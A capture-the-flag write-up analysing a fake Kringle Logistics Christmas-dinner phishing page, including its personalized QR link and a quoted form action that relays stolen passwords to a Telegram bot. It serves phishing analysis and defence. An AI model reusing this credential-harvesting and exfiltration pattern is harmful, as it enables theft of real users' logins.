# Kringle Logistics — Staff Christmas Dinner Phishing

**Platform:** MetaCTF  
**Category:** Phishing / Web Analysis

## Scenario

An employee at Kringle Logistics reported receiving a suspicious email inviting her to a staff Christmas dinner. Facilities never booked one, and nobody else at the depot received a copy. She had already scanned the QR code in the email. We were given the phishing endpoint to investigate.

## Walkthrough

### Step 1 — Inspect the landing page source

We started by curling the endpoint and reading the page source rather than visiting it in a browser. The page looked like a legitimate Kringle Logistics staff notice about a Christmas dinner, complete with an RSVP QR code.

In the JavaScript we found how the QR code was generated:

```javascript
var recipient = 'dana.whitfield@kringlelogistics.com';
var target = origin + '/login?auth=' + encodeURIComponent(btoa(recipient));
```

The QR code embeds the victim's email address base64-encoded in the URL. This is the personalization trick — the phishing link already knows who the victim is.

### Step 2 — Follow the QR code URL

We curled the `/login?auth=<base64>` path. It served a fake corporate SSO page ("Kringle Mail | Sign in") that:

- Pre-filled the victim's email decoded from the `auth` parameter
- Displayed the victim's avatar initial
- Asked for their work password

The pre-filled email makes the page look like a real corporate login — the victim sees their own identity and assumes it's legitimate.

### Step 3 — Analyze the credential exfiltration

Inspecting the login form's `action` attribute revealed the exfiltration channel:

```html
<form method="post" action="/gate.php?relay=https%3A//api.telegram.org/bot<id>/sendMessage&chat_id=<id>">
```

Stolen credentials would be relayed to a Telegram bot. This is a common technique — Telegram bots are free, anonymous, and provide instant notification to the attacker.

### Step 4 — Find the hidden flag

Inside the form, a hidden input field named `nonce` contained a base64-encoded value. Decoding it with `echo -n "<value>" | base64 -d` revealed the flag.

## Phishing Indicators Summary

| Indicator | Detail |
|-----------|--------|
| Spear phishing | Only one employee received it |
| Personalized QR | QR encodes the victim's email — the link knows who scanned it |
| Fake SSO | Mimics corporate branding with pre-filled identity |
| Telegram exfil | Credentials POST to a Telegram bot API |
| Social engineering | Urgency via RSVP deadline, trust via company branding |

## Key Takeaway

The phishing link was personalized per-victim. The QR code embedded the target's email, so the fake login page could pre-populate their identity — a social engineering trick that builds false trust before the victim even types anything.
